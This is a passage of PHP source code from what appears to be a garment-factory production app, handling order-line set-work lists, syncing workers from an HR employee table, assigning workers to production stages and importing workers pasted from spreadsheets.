            return ['ok' => false, 'error' => 'Work has already been booked against a job that only exists on this order. '
                . 'Dropping the copy would leave those wages pointing at nothing.'];
        db()->prepare("DELETE FROM zp_line_set_ops WHERE proforma_item_id=?")->execute([$proformaItemId]);
    } catch (Throwable $e) { return ['ok' => false, 'error' => 'Could not drop the copy.']; }
    return ['ok' => true, 'error' => ''];
}

/* THE ONE ANSWER TO "WHAT SET WORK DOES THIS LINE NEED?"
 *
 * Every screen asks this — the order form, Daily Entry, Assembly, Costing —
 * so the choice between the product's list and the line's own copy is made
 * HERE and nowhere else. A screen that decided it for itself would be the
 * one that disagrees.
 *
 * Each row carries `kind`, which is what zp_entries.op_kind must be set to
 * when work is booked against it, and `from` so a screen can say where the
 * row came from without working it out again. */
function zp_line_set_work(int $proformaItemId, int $productId, int $sizeId = 0): array {
    zp_ensure_schema();
    $out = [];
    if ($proformaItemId > 0 && zp_line_has_own_set($proformaItemId)) {
        try {
            $st = db()->prepare("SELECT * FROM zp_line_set_ops WHERE proforma_item_id=? AND is_active=1 ORDER BY seq, id");
            $st->execute([$proformaItemId]);
            foreach ($st->fetchAll() as $r) {
                $out[] = [
                    'id'    => (int)$r['id'],
                    'kind'  => 'line',
                    'from'  => $r['set_op_id'] !== null ? 'product' : 'added',
                    'set_op_id' => $r['set_op_id'] !== null ? (int)$r['set_op_id'] : 0,
                    'stage_id'  => (int)($r['stage_id'] ?? 0),
                    'name'  => (string)$r['operation_name'],
                    'rate'  => (float)$r['rate'],
                    'lim'   => isset($r['limit_qty']) && $r['limit_qty'] !== null ? (float)$r['limit_qty'] : null,
                ];
            }
        } catch (Throwable $e) {}
        return $out;
    }
    $rates = zp_set_rate_map($productId);
    foreach (zp_set_ops($productId, true) as $o) {
        $out[] = [
            'id'    => (int)$o['id'],
            'kind'  => 'set',
            'from'  => 'product',
            'set_op_id' => (int)$o['id'],
            'stage_id'  => (int)($o['stage_id'] ?? 0),
            'name'  => (string)$o['operation_name'],
            'rate'  => zp_set_rate_for((int)$o['id'], (float)$o['rate'], $rates, $sizeId),
        ];
    }
    return $out;
}

/* What one set of this product costs in set work, at one size. Costing reads
   this; a set used to be priced on part work alone. */
function zp_set_work_cost(int $productId, int $sizeId = 0): float {
    $t = 0.0;
    foreach (zp_line_set_work(0, $productId, $sizeId) as $r) $t += (float)$r['rate'];
    return round($t, 2);
}

/* SETS ALREADY MADE ON ONE SET JOB OF ONE LINE.
   A line that took its own copy after work started has its earlier sets filed
   under the PRODUCT's job id (op_kind 'set'); its copy keeps that id in
   set_op_id, so both are counted — otherwise taking a copy would quietly
   reset the count and let the same sets be paid twice (26 Nov 2026). */
function zp_set_done(array $prog, int $itemId, array $w): float {
    $n = (float)($prog['set'][$itemId][$w['kind']][(int)$w['id']] ?? 0);
    if ($w['kind'] === 'line' && (int)($w['set_op_id'] ?? 0) > 0) $n += (float)($prog['set'][$itemId]['set'][(int)$w['set_op_id']] ?? 0);
    return $n;
}

/* Saves an order line's own list, in screen order.
   $rows = [ ['id','set_op_id','stage_id','operation_name','rate','off'], ... ]
   A row marked off is kept and switched off — see the table comment. */
function zp_save_line_set_ops(int $proformaItemId, array $rows): array {
    zp_ensure_schema();
    if ($proformaItemId <= 0) return ['ok' => false, 'error' => 'No order line.'];
    try {
        db()->beginTransaction();
        $keep = [];
        $ins = db()->prepare("INSERT INTO zp_line_set_ops
            (proforma_item_id,set_op_id,seq,stage_id,operation_name,rate,is_active) VALUES (?,?,?,?,?,?,?)");
        $upd = db()->prepare("UPDATE zp_line_set_ops SET seq=?,stage_id=?,operation_name=?,rate=?,is_active=?
                              WHERE id=? AND proforma_item_id=?");
        $seq = 0;
        foreach ($rows as $r) {
            $name = trim((string)($r['operation_name'] ?? ''));
            if ($name === '') continue;
            $seq++;
            $stage = (int)($r['stage_id'] ?? 0) ?: null;
            $rate  = round((float)($r['rate'] ?? 0), 2);
            $on    = empty($r['off']) ? 1 : 0;
            $id    = (int)($r['id'] ?? 0);
            if ($id > 0) {
                $upd->execute([$seq, $stage, mb_substr($name, 0, 120), $rate, $on, $id, $proformaItemId]);
                $keep[] = $id;
            } else {
                $sop = (int)($r['set_op_id'] ?? 0) ?: null;
                $ins->execute([$proformaItemId, $sop, $seq, $stage, mb_substr($name, 0, 120), $rate, $on]);
                $keep[] = (int)db()->lastInsertId();
            }
        }
        /* Anything the screen did not send back is switched off, not deleted —
           the same rule, so a row can always be put back with the ↩. */
        if ($keep) {
            $in = implode(',', array_fill(0, count($keep), '?'));
            $st = db()->prepare("UPDATE zp_line_set_ops SET is_active=0
                                 WHERE proforma_item_id=? AND id NOT IN ($in)");
            $st->execute(array_merge([$proformaItemId], $keep));
        }
        db()->commit();
    } catch (Throwable $e) {
        try { db()->rollBack(); } catch (Throwable $e2) {}
        return ['ok' => false, 'error' => 'Could not save the set work for this order.'];
    }
    return ['ok' => true, 'error' => ''];
}

/* HAS THE PRODUCT'S LIST MOVED SINCE THIS COPY WAS TAKEN?
   A copy is a copy and never follows the master — but it must never go quiet
   about it either. Returns the product's active jobs that this line's copy
   has never heard of. */
function zp_line_set_drift(int $proformaItemId, int $productId): array {
    if (!zp_line_has_own_set($proformaItemId)) return [];
    $mine = [];
    try {
        $st = db()->prepare("SELECT set_op_id FROM zp_line_set_ops WHERE proforma_item_id=? AND set_op_id IS NOT NULL");
        $st->execute([$proformaItemId]);
        foreach ($st->fetchAll() as $r) $mine[(int)$r['set_op_id']] = true;
    } catch (Throwable $e) { return []; }
    $new = [];
    foreach (zp_set_ops($productId, true) as $o)
        if (!isset($mine[(int)$o['id']])) $new[] = $o;
    return $new;
}

/* ============================================================
   WORKERS
   ============================================================ */
function zp_workers(bool $activeOnly = false): array {
    zp_ensure_schema();
    zp_people_sync();
    /* THE PICKERS OFFER ONLY PEOPLE FROM PEOPLE FINANCE (owner's decision,
       18 Nov 2026). An old production worker who is not there keeps every
       wage already booked to them and stays on the history lists — the
       full list, $activeOnly = false — but is not offered for new work. */
    $where = $activeOnly ? " WHERE is_active=1" . (zp_people_in_use() ? " AND att_employee_id IS NOT NULL" : "") : "";
    try { return db()->query("SELECT * FROM zp_workers" . $where . " ORDER BY worker_name")->fetchAll(); }
    catch (Throwable $e) {
        try { return db()->query("SELECT * FROM zp_workers" . ($activeOnly ? " WHERE is_active=1" : "") . " ORDER BY worker_name")->fetchAll(); }
        catch (Throwable $e2) { return []; }
    }
}

/* ============================================================
   PEOPLE FINANCE IS THE ONLY LIST OF PEOPLE
   ============================================================
   Owner, 18 Nov 2026: "i only need everything from now on from
   att_finance.php#people". Production keeps its own worker rows — every
   wage ever booked points at one, by id — but their code, name,
   department and on-the-roll state are copied from People Finance ›
   Employees, never typed here:

     · a person in People Finance gets a production worker of their own,
       under their production code (the "Production worker code" on their
       card, or else their employee code);
     · an existing worker is matched first by the link already made, then
       by that code, and from then on follows the person: renamed, moved,
       left — all of it shows in production by itself;
     · a worker nobody in People Finance matches is left exactly as it is,
       wages and all, and listed on Production Workers to be made inactive.

   Cheap to call on every page: it compares one fingerprint of the
   employee list with the one it last worked from, and only does the work
   when that changed. Which stages a person works stays on Production
   Workers — that is production's own decision. */
function zp_people_in_use(): bool {
    static $on = null;
    if ($on !== null) return $on;
    try { $on = (int)db()->query("SELECT COUNT(*) FROM att_employees")->fetchColumn() > 0; }
    catch (Throwable $e) { $on = false; }
    return $on;
}

function zp_people_sync(bool $force = false): array {
    if (!zp_people_in_use()) return ['ok' => true, 'skipped' => true];
    try { db()->query("SELECT att_employee_id FROM zp_workers LIMIT 1"); }
    catch (Throwable $e) {
        try { db()->exec("ALTER TABLE zp_workers ADD COLUMN att_employee_id BIGINT UNSIGNED NULL DEFAULT NULL"); } catch (Throwable $e2) { return ['ok' => false, 'error' => 'no link column']; }
    }
    try {
        $fp = (string)db()->query("SELECT CONCAT(COUNT(*), '|', COALESCE(SUM(CRC32(CONCAT_WS('|', e.id, e.code, COALESCE(e.worker_code, ''), e.full_name, e.active, COALESCE(d.name, '')))), 0))
                                     FROM att_employees e LEFT JOIN att_departments d ON d.id = e.department_id")->fetchColumn();
        $fp .= '|' . (string)db()->query("SELECT CONCAT(COUNT(*), '|', COALESCE(MAX(id), 0), '|', COALESCE(SUM(CRC32(CONCAT_WS('|', id, worker_code, worker_name, COALESCE(department, ''), is_active, COALESCE(att_employee_id, 0)))), 0)) FROM zp_workers")->fetchColumn();
    } catch (Throwable $e) { return ['ok' => false, 'error' => $e->getMessage()]; }
    if (!$force && zp_meta_get('people_fp') === $fp) return ['ok' => true, 'skipped' => true];

    $emps = db()->query("SELECT e.id, e.code, e.worker_code, e.full_name, e.active, d.name AS dept
                           FROM att_employees e LEFT JOIN att_departments d ON d.id = e.department_id ORDER BY e.id")->fetchAll();
    $ws = db()->query("SELECT id, worker_code, worker_name, department, is_active, att_employee_id FROM zp_workers")->fetchAll();
    $byEmp = []; $byCode = []; $empIds = [];
    foreach ($emps as $e) $empIds[(int)$e['id']] = true;
    foreach ($ws as $i => $w) {
        if ($w['att_employee_id'] !== null && isset($empIds[(int)$w['att_employee_id']])) $byEmp[(int)$w['att_employee_id']] = $i;
        $byCode[mb_strtoupper(trim((string)$w['worker_code']))] = $i;
    }
    $added = 0; $updated = 0; $conflicts = [];
    $upd = db()->prepare("UPDATE zp_workers SET worker_code = ?, worker_name = ?, department = ?, is_active = ?, att_employee_id = ? WHERE id = ?");
    $ins = db()->prepare("INSERT INTO zp_workers (worker_code, worker_name, department, is_active, att_employee_id) VALUES (?,?,?,?,?)");
    foreach ($emps as $e) {
        $eid = (int)$e['id'];
        $code = mb_strtoupper(trim((string)($e['worker_code'] ?? '') !== '' ? (string)$e['worker_code'] : (string)$e['code']));
        if ($code === '' || mb_strlen($code) > ZP_CODE_MAX) { $conflicts[] = $code . ' (too long)'; continue; }
        $name = mb_substr(trim((string)$e['full_name']), 0, 120);
        $dept = $e['dept'] !== null && trim((string)$e['dept']) !== '' ? mb_substr(trim((string)$e['dept']), 0, 60) : null;
        $act = (int)$e['active'] ? 1 : 0;
        $i = $byEmp[$eid] ?? null;
        if ($i === null && isset($byCode[$code])) {
            $c = $ws[$byCode[$code]];
            if ($c['att_employee_id'] === null || !isset($empIds[(int)$c['att_employee_id']]) || (int)$c['att_employee_id'] === $eid) $i = $byCode[$code];
            else { $conflicts[] = $code; continue; }                       // that code is somebody else's
        }
        if ($i === null) {
            try { $ins->execute([$code, $name, $dept, $act, $eid]); $added++; } catch (Throwable $ex) { $conflicts[] = $code; }
            continue;
        }
        $w = $ws[$i];
        $newCode = $code;
        if (mb_strtoupper(trim((string)$w['worker_code'])) !== $code && isset($byCode[$code]) && $byCode[$code] !== $i) $newCode = (string)$w['worker_code']; // code taken: keep the old one
        if ((string)$w['worker_code'] !== $newCode || (string)$w['worker_name'] !== $name || (string)($w['department'] ?? '') !== (string)($dept ?? '')
            || (int)$w['is_active'] !== $act || (int)($w['att_employee_id'] ?? 0) !== $eid) {
            try { $upd->execute([$newCode, $name, $dept, $act, $eid, (int)$w['id']]); $updated++; } catch (Throwable $ex) { $conflicts[] = $code; }
        }
    }
    /* a link to somebody deleted from People Finance is let go — the worker stays, with their wages */
    try { db()->exec("UPDATE zp_workers w LEFT JOIN att_employees e ON e.id = w.att_employee_id SET w.att_employee_id = NULL WHERE w.att_employee_id IS NOT NULL AND e.id IS NULL"); } catch (Throwable $e) {}
    try {
        $fp = (string)db()->query("SELECT CONCAT(COUNT(*), '|', COALESCE(SUM(CRC32(CONCAT_WS('|', e.id, e.code, COALESCE(e.worker_code, ''), e.full_name, e.active, COALESCE(d.name, '')))), 0))
                                     FROM att_employees e LEFT JOIN att_departments d ON d.id = e.department_id")->fetchColumn()
            . '|' . (string)db()->query("SELECT CONCAT(COUNT(*), '|', COALESCE(MAX(id), 0), '|', COALESCE(SUM(CRC32(CONCAT_WS('|', id, worker_code, worker_name, COALESCE(department, ''), is_active, COALESCE(att_employee_id, 0)))), 0)) FROM zp_workers")->fetchColumn();
        zp_meta_set('people_fp', $fp);
    } catch (Throwable $e) {}
    return ['ok' => true, 'added' => $added, 'updated' => $updated, 'conflicts' => $conflicts];
}

/* Production workers nobody in People Finance matches: kept with their wages, not offered for new work. */
function zp_workers_not_in_people(): array {
    if (!zp_people_in_use()) return [];
    zp_people_sync();
    try { return db()->query("SELECT * FROM zp_workers WHERE att_employee_id IS NULL AND is_active = 1 ORDER BY worker_name")->fetchAll(); }
    catch (Throwable $e) { return []; }
}

/* How long a worker code may be. One number, in one place, read by the
   save, by the paste grid, by the HR sync and by the two boxes on screen —
   so they cannot disagree about what will be accepted. */
const ZP_CODE_MAX = 40;

function zp_save_worker(int $id, string $code, string $name, ?string $dept, int $active): array {
    zp_ensure_schema();
    $code = strtoupper(trim($code));
    $name = trim($name);
    /* REFUSED HERE, NOT TRUNCATED BY THE DATABASE. A code that is cut down
       to fit is a different person's code, and nothing on any screen would
       ever say so. */
    if (mb_strlen($code) > ZP_CODE_MAX)
        return ['ok' => false, 'id' => 0, 'error' => 'The code "' . $code . '" is '
              . mb_strlen($code) . ' characters — longer than the ' . ZP_CODE_MAX
              . ' this app stores. Shorten it, or tell me and I will widen the column.'];
    $dept = ($dept === null || trim($dept) === '') ? null : trim($dept);
    if ($name === '') return ['ok' => false, 'id' => 0, 'error' => 'Worker name is required.'];
    if ($code === '') {
        /* A CODE IS GIVEN, NOT DEMANDED. Asking a data-entry clerk to invent a
           unique code for 200 workers is how you get W1, w1 and W01 for the
           same person. W001 upward, derived from what is already there. */
        try {
            $n = (int)db()->query("SELECT COUNT(*) FROM zp_workers")->fetchColumn();
        } catch (Throwable $e) { $n = 0; }
        do {
            $n++;
            $code = 'W' . str_pad((string)$n, 3, '0', STR_PAD_LEFT);
            $c = db()->prepare("SELECT COUNT(*) FROM zp_workers WHERE worker_code=?");
            $c->execute([$code]);
        } while ((int)$c->fetchColumn() > 0 && $n < 100000);
    }
    $dup = db()->prepare("SELECT id FROM zp_workers WHERE worker_code=? AND id<>?");
    $dup->execute([$code, $id]);
    if ($dup->fetchColumn()) return ['ok' => false, 'id' => 0, 'error' => 'Code "' . $code . '" already belongs to another worker.'];

    if ($id > 0) {
        db()->prepare("UPDATE zp_workers SET worker_code=?, worker_name=?, department=?, is_active=? WHERE id=?")
            ->execute([$code, $name, $dept, $active ? 1 : 0, $id]);
        return ['ok' => true, 'id' => $id, 'error' => ''];
    }
    db()->prepare("INSERT INTO zp_workers (worker_code, worker_name, department, is_active) VALUES (?,?,?,?)")
        ->execute([$code, $name, $dept, $active ? 1 : 0]);
    return ['ok' => true, 'id' => (int)db()->lastInsertId(), 'error' => ''];
}

/* ---------------------------------------- which stages a worker works */

/* EVERY worker's allotment in one query, not one query per worker.
   [worker_id => [stage_id, stage_id, ...]]. A worker with nothing allotted is
   simply absent from the map, and absent means EVERY stage — see
   zp_worker_does_stage() below, which is the only place that is decided. */
function zp_worker_stage_map(): array {
    zp_ensure_schema();
    $out = [];
    try {
        foreach (db()->query("SELECT worker_id, stage_id FROM zp_worker_stage")->fetchAll() as $r)
            $out[(int)$r['worker_id']][] = (int)$r['stage_id'];
    } catch (Throwable $e) {}
    return $out;
}

function zp_worker_stages(int $workerId): array {
    return zp_worker_stage_map()[$workerId] ?? [];
}

/* THE ONE RULE, STATED ONCE.
   Nothing allotted = available for everything. This is what keeps the whole
   feature additive: an empty table behaves exactly as the app did before it
   existed. Every screen asks this function rather than testing in_array
   itself, so no screen can drift into hiding people. */
/* WHO MAY BE OFFERED FOR A STAGE — and the rule changed once, on purpose.
   ====================================================================

   IT USED TO BE: nothing allotted means every stage. That was right while
   the table shipped empty — on day one it returned true for everybody and
   the screen behaved exactly as it had before the allotment existed.

   IT IS NO LONGER RIGHT, and he said why:

     "some worker are not related to direct production so do not want show
      them on production pages if no relevant stage"

   Two hundred people arrived from the HR app in one go — Head Office, the
   kitchen, fashion, the garment units, all of them. Under the old rule every
   one of those passed every stage, so allotting forty people to Cutting
   narrowed the Cutting list from 200 to 200. The allotment did nothing.

   SO: ONCE A STAGE HAS ANYBODY NAMED ON IT, ONLY THOSE PEOPLE ARE OFFERED.
   Somebody allotted nothing at all is not "available for everything" any
   more — they are simply not production, which is the truth about the man
   in the kitchen.

   THE SAFETY NET IS NOT IN THIS FUNCTION, and that matters. A stage NOBODY
   has been allotted to yet must still offer the whole floor, or the day this
   file is uploaded the entry screen offers nobody. That is decided by the
   caller, which counts how many people name the stage before it narrows at
   all — see production_entry.php. It means he can do Cutting this morning
   and Cutting starts narrowing immediately, while Stitching keeps working
   exactly as before until he gets to it.

   And nobody is ever unreachable: typing a name searches everybody, and the
   list says how many it is holding back and why. */
function zp_worker_does_stage(array $map, int $workerId, int $stageId): bool {
    if ($stageId <= 0) return true;           // an operation with no stage asks nobody to prove anything
    $mine = $map[$workerId] ?? [];
    return $mine ? in_array($stageId, $mine, true) : false;
}

/* ============================================================
   ALLOTTING STAGES TO TWO HUNDRED PEOPLE WITHOUT OPENING TWO HUNDRED FORMS
   ============================================================

   "as already sync with my app so each worker edit then choose stage
    dificult for me for the first time so guide me to apply stage as ease
    as see we have more than 200 worker just sync"

   The answer is already in the data he synced: every worker carries a
   DEPARTMENT, and a department is what decides the work. MADEUPS UNIT # 1
   cuts and stitches; HEAD OFFICE does neither. Two hundred edits become
   eight or ten.

   zp_dept_stage_picture() reads what is there now, per department, so the
   screen can show him where he has got to rather than asking him to
   remember. zp_apply_dept_stages() writes a whole department at once. */

/* [dept => ['n'=>people, 'stages'=>[stage_id => how many of them have it],
             'none'=>how many have no stage at all]] */
function zp_dept_stage_picture(): array {
    zp_ensure_schema();
    $map = zp_worker_stage_map();
    $out = [];
    foreach (zp_workers(true) as $w) {
        /* A WORKER WITH NO DEPARTMENT IS NOT DROPPED. They would be the one
           group nobody could ever reach from this screen. They get their own
           row, named for what they are. */
        $d = trim((string)($w['department'] ?? ''));
        if ($d === '') $d = '(no department)';
        if (!isset($out[$d])) $out[$d] = ['n' => 0, 'stages' => [], 'none' => 0];
        $out[$d]['n']++;
        $mine = $map[(int)$w['id']] ?? [];
        if (!$mine) { $out[$d]['none']++; continue; }
        foreach ($mine as $sid) $out[$d]['stages'][(int)$sid] = ($out[$d]['stages'][(int)$sid] ?? 0) + 1;
    }
    uksort($out, 'strnatcasecmp');
    return $out;
}

/* $want = [department => [stage_id, ...]]. A department mapped to an empty
   list is a real answer and means "these people do no production" — which is
   the only way to say it about Head Office and the kitchen.

   $replace = true  the department's people end up with exactly these stages
              false these stages are ADDED to whatever each already has

   Only ACTIVE workers are touched: somebody switched off should not be
   quietly re-tooled by a bulk action aimed at their old department. */
function zp_apply_dept_stages(array $want, bool $replace = true): array {
    zp_ensure_schema();
    $valid = [];
    foreach (zp_stage_all(false) as $s) $valid[(int)$s['id']] = true;

    $map = zp_worker_stage_map();
    $byDept = [];
    foreach (zp_workers(true) as $w) {
        $d = trim((string)($w['department'] ?? ''));
        if ($d === '') $d = '(no department)';
        $byDept[$d][] = (int)$w['id'];
    }

    $people = 0; $depts = 0;
    db()->beginTransaction();
    try {
        foreach ($want as $dept => $stages) {
            $dept = (string)$dept;
            if (!isset($byDept[$dept])) continue;          // a department with nobody in it
            $clean = [];
            foreach ((array)$stages as $sid) { $sid = (int)$sid; if ($sid > 0 && isset($valid[$sid])) $clean[$sid] = true; }
            $depts++;
            foreach ($byDept[$dept] as $wid) {
                $final = $replace ? $clean : ($clean + array_flip($map[$wid] ?? []));
                zp_save_worker_stages($wid, array_keys($final));
                $people++;
            }
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'people' => 0, 'depts' => 0,
                'error' => 'Nothing was changed. ' . $e->getMessage()];
    }
    return ['ok' => true, 'people' => $people, 'depts' => $depts, 'error' => ''];
}

/* Replaces a worker's allotment with exactly what was ticked.
   An empty list is a legitimate answer — it puts the worker back to "any
   stage" — so this deletes first and only then inserts. Unknown stage ids are
   dropped rather than refused: a stage removed while the form was open should
   not cost somebody their other five ticks. */
/* MANY PEOPLE, ONE STAGE (owner, 18 Nov 2026: "in one dept some workers are
   only for one stage, others for another — allow selecting many and applying
   one stage"). Adds and/or takes off stages for every worker id given, and
   leaves every other stage they have exactly as it was. Answers with the
   stages each of them has now, so the screen can redraw without a reload. */
function zp_stage_bulk(array $workerIds, array $addIds, array $removeIds): array {
    zp_ensure_schema();
    $valid = [];
    foreach (zp_stage_all(false) as $s) $valid[(int)$s['id']] = true;
    $ids = array_values(array_unique(array_filter(array_map('intval', $workerIds), fn($x) => $x > 0)));
    $add = array_values(array_unique(array_filter(array_map('intval', $addIds), fn($x) => isset($valid[$x]))));
    $rem = array_values(array_unique(array_filter(array_map('intval', $removeIds), fn($x) => isset($valid[$x]))));
    if (!$ids) return ['ok' => false, 'error' => 'Tick at least one person.'];
    if (!$add && !$rem) return ['ok' => false, 'error' => 'Choose a stage.'];
    $in = implode(',', array_fill(0, count($ids), '?'));
    $known = db()->prepare("SELECT id FROM zp_workers WHERE id IN ($in)");
    $known->execute($ids);
    $ids = array_map('intval', $known->fetchAll(PDO::FETCH_COLUMN));
    if (!$ids) return ['ok' => false, 'error' => 'Those people were not found — reload the page.'];
    db()->beginTransaction();
    try {
        if ($rem) {
            $in = implode(',', array_fill(0, count($ids), '?')); $inS = implode(',', array_fill(0, count($rem), '?'));
            db()->prepare("DELETE FROM zp_worker_stage WHERE worker_id IN ($in) AND stage_id IN ($inS)")->execute(array_merge($ids, $rem));
        }
        if ($add) {
            $ins = db()->prepare("INSERT IGNORE INTO zp_worker_stage (worker_id, stage_id) VALUES (?,?)");
            foreach ($ids as $w) foreach ($add as $sid) $ins->execute([$w, $sid]);
        }
        db()->commit();
    } catch (Throwable $e) {
        if (db()->inTransaction()) db()->rollBack();
        return ['ok' => false, 'error' => 'Could not save: ' . $e->getMessage()];
    }
    $map = zp_worker_stage_map();
    $now = [];
    foreach ($ids as $w) $now[$w] = array_values(array_map('intval', $map[$w] ?? []));
    return ['ok' => true, 'n' => count($ids), 'stages' => $now];
}

/* MANY PEOPLE'S STAGES IN ONE SAVE (owner, 28 Nov 2026: "did not talk to
   server live … save at last with Ctrl+S"). $want = [worker id => [stage ids]]
   is each person's whole list as the screen now shows it; $was = the list the
   screen started from. A person whose stages changed in the meantime (another
   tab, another user) is not overwritten: the whole save is refused and names
   them. One transaction — all or nothing. */
function zp_hidden_workers(): array {
    zp_ensure_schema();
    $o = [];
    try { foreach (db()->query("SELECT worker_id FROM zp_worker_hidden")->fetchAll() as $r) $o[(int)$r['worker_id']] = true; } catch (Throwable $e) {}
    return $o;
}

/* $hide = [worker id => true (remove from the list) | false (put back)],
   sent in the same Save. A person removed loses every stage in the same
   transaction, so they drop off Daily Entry at once; put back, they return
   with no stage, under "No stage". */
function zp_stage_save_many(array $want, array $was, array $hide = []): array {
    zp_ensure_schema();
    $valid = [];
    foreach (zp_stage_all(false) as $s) $valid[(int)$s['id']] = true;
    $clean = function ($list) use ($valid) { $o = []; foreach ((array)$list as $x) { $x = (int)$x; if (isset($valid[$x])) $o[$x] = $x; } ksort($o); return array_values($o); };
    $sids = array_values(array_unique(array_filter(array_map('intval', array_keys($want)), fn($x) => $x > 0)));
    $hids = array_values(array_unique(array_filter(array_map('intval', array_keys($hide)), fn($x) => $x > 0)));
    $ids  = array_values(array_unique(array_merge($sids, $hids)));
    if (!$ids) return ['ok' => false, 'error' => 'Nothing to save.'];
    if (count($ids) > 2000) return ['ok' => false, 'error' => 'Too many people in one save.'];
    $in = implode(',', array_fill(0, count($ids), '?'));
    $st = db()->prepare("SELECT id, worker_name FROM zp_workers WHERE id IN ($in)"); $st->execute($ids);
    $names = []; foreach ($st->fetchAll() as $r) $names[(int)$r['id']] = (string)$r['worker_name'];
    $map = zp_worker_stage_map(); $moved = [];
    foreach ($ids as $w) {
        if (!isset($names[$w])) return ['ok' => false, 'error' => 'Somebody on the list was not found — reload the page.'];
        if (in_array($w, $sids, true) && $clean($was[$w] ?? []) !== $clean($map[$w] ?? [])) $moved[] = $names[$w];
    }
    if ($moved) return ['ok' => false, 'error' => 'These people were changed by someone else since you opened the page: ' . implode(', ', array_slice($moved, 0, 8)) . (count($moved) > 8 ? '…' : '') . '. Reload, then make your changes again. Nothing was saved.'];
    $by = function_exists('current_user') ? (int)((current_user()['id'] ?? 0)) : 0;
    db()->beginTransaction();
    try {
        $del = db()->prepare("DELETE FROM zp_worker_stage WHERE worker_id=?");
        $ins = db()->prepare("INSERT INTO zp_worker_stage (worker_id, stage_id) VALUES (?,?)");
        foreach ($sids as $w) { $del->execute([$w]); if (empty($hide[$w])) foreach ($clean($want[$w]) as $sid) $ins->execute([$w, $sid]); }
        $hOn  = db()->prepare("INSERT IGNORE INTO zp_worker_hidden (worker_id, hidden_by) VALUES (?,?)");
        $hOff = db()->prepare("DELETE FROM zp_worker_hidden WHERE worker_id=?");
        foreach ($hids as $w) { if ($hide[$w]) { $del->execute([$w]); $hOn->execute([$w, $by ?: null]); } else $hOff->execute([$w]); }
        db()->commit();
    } catch (Throwable $e) {
        if (db()->inTransaction()) db()->rollBack();
        return ['ok' => false, 'error' => 'Could not save: ' . $e->getMessage() . ' Nothing was saved.'];
    }
    $map = zp_worker_stage_map(); $hid = zp_hidden_workers(); $out = []; $hout = [];
    foreach ($ids as $w) { $out[$w] = $clean($map[$w] ?? []); $hout[$w] = isset($hid[$w]); }
    return ['ok' => true, 'n' => count($ids), 'stages' => $out, 'hidden' => $hout];
}

function zp_save_worker_stages(int $workerId, array $stageIds): void {
    zp_ensure_schema();
    if ($workerId <= 0) return;
    $valid = [];
    foreach (zp_stage_all(false) as $s) $valid[(int)$s['id']] = true;
    $want = [];
    foreach ($stageIds as $sid) { $sid = (int)$sid; if ($sid > 0 && isset($valid[$sid])) $want[$sid] = true; }
    try {
        db()->prepare("DELETE FROM zp_worker_stage WHERE worker_id=?")->execute([$workerId]);
        if ($want) {
            $ins = db()->prepare("INSERT INTO zp_worker_stage (worker_id, stage_id) VALUES (?,?)");
            foreach (array_keys($want) as $sid) $ins->execute([$workerId, $sid]);
        }
    } catch (Throwable $e) {}
}

/* ============================================================
   MANY WORKERS AT ONCE — pasted out of Excel
   ============================================================

   Three hundred people were being typed in one at a time. A block pasted
   from a spreadsheet arrives as rows of [code, name, department, stages].

   NOTHING IS WRITTEN UNTIL EVERY ROW PASSES, which is the same rule
   zp_book() follows and for the same reason: a half-saved sheet is worse
   than a refused one. You cannot tell which half went in, and pasting it
   again to be sure creates every worker in that half twice. A refusal names
   the row and the reason, the sheet stays on screen, and one correction
   fixes it.

   WHAT REFUSES A ROW, AND WHAT ONLY WARNS:

     no name                 refuses — a worker is their name
     a code already in use   refuses, naming who has it
     the same code twice
       inside the paste      refuses — the second would overwrite the first
     a stage that matches
       nothing               refuses, naming it. A typo would otherwise
                             leave that person on EVERY stage, which is the
                             widest setting there is and the opposite of
                             what was meant.
     a name already on
       the list              WARNS only. Two Muhammad Aslams on a floor of
                             three hundred is ordinary, and refusing it
                             would make the honest case impossible.
*/
function zp_import_workers(array $rows): array {
    zp_ensure_schema();
    $stages = [];
    foreach (zp_stage_all(false) as $s) $stages[mb_strtolower(trim($s['name']))] = (int)$s['id'];

    $have = [];   // code => name, as the list stands now
    $names = [];
    foreach (zp_workers(false) as $w) {
        $have[mb_strtoupper(trim((string)$w['worker_code']))] = (string)$w['worker_name'];
        $names[mb_strtolower(trim((string)$w['worker_name']))] = true;
    }

    $errors = []; $warn = []; $ready = []; $seen = [];
    foreach ($rows as $i => $r) {
        $line = 'Row ' . ($i + 1);
        $code = mb_strtoupper(trim((string)($r['code'] ?? '')));
        $name = trim(preg_replace('/\s+/', ' ', (string)($r['name'] ?? '')));
        $dept = trim(preg_replace('/\s+/', ' ', (string)($r['dept'] ?? '')));
        $stxt = trim((string)($r['stages'] ?? ''));

        /* A ROW WITH NOTHING ON IT IS NOT A MISTAKE. A pasted block almost
           always carries a trailing blank line, and refusing the sheet for
           it would be maddening. */
        if ($code === '' && $name === '' && $dept === '' && $stxt === '') continue;

        if ($name === '') { $errors[] = "$line: there is no name."; continue; }
        if (mb_strlen($name) > 120) $name = mb_substr($name, 0, 120);
        if (mb_strlen($dept) > 60)  $dept = mb_substr($dept, 0, 60);

        if ($code !== '') {
            if (mb_strlen($code) > ZP_CODE_MAX) { $errors[] = "$line: the code \"$code\" is longer than " . ZP_CODE_MAX . " characters."; continue; }
            if (isset($have[$code])) { $errors[] = "$line: code $code already belongs to " . $have[$code] . "."; continue; }
            if (isset($seen[$code])) { $errors[] = "$line: code $code is used twice in this paste (also row " . $seen[$code] . ")."; continue; }
            $seen[$code] = $i + 1;
        }

        /* Stages separated by a comma, a slash, a semicolon or a pipe —
           whichever the spreadsheet happened to use. */
        $sids = []; $bad = [];
        foreach (preg_split('/[,\/;|]+/', $stxt) as $bit) {
            $bit = trim($bit);
            if ($bit === '') continue;
            $k = mb_strtolower($bit);
            if (isset($stages[$k])) $sids[] = $stages[$k];
            else $bad[] = $bit;
        }
        if ($bad) {
            $errors[] = "$line: no stage is called \"" . implode('", "', $bad) . "\". "
                      . ($stages ? 'The stages are: ' . implode(', ', array_map(
                            fn($s) => $s['name'], zp_stage_all(false))) . '.'
                                 : 'No stages have been set up yet.');
            continue;
        }

        if (isset($names[mb_strtolower($name)])) $warn[] = $name;
        $ready[] = ['code' => $code, 'name' => $name, 'dept' => $dept !== '' ? $dept : null, 'stages' => $sids];
    }

    if ($errors) return ['ok' => false, 'errors' => $errors, 'saved' => 0, 'warn' => []];
    if (!$ready)  return ['ok' => false, 'errors' => ['There is nothing to add — every row is empty.'], 'saved' => 0, 'warn' => []];

    $saved = 0;
    try {
        db()->beginTransaction();
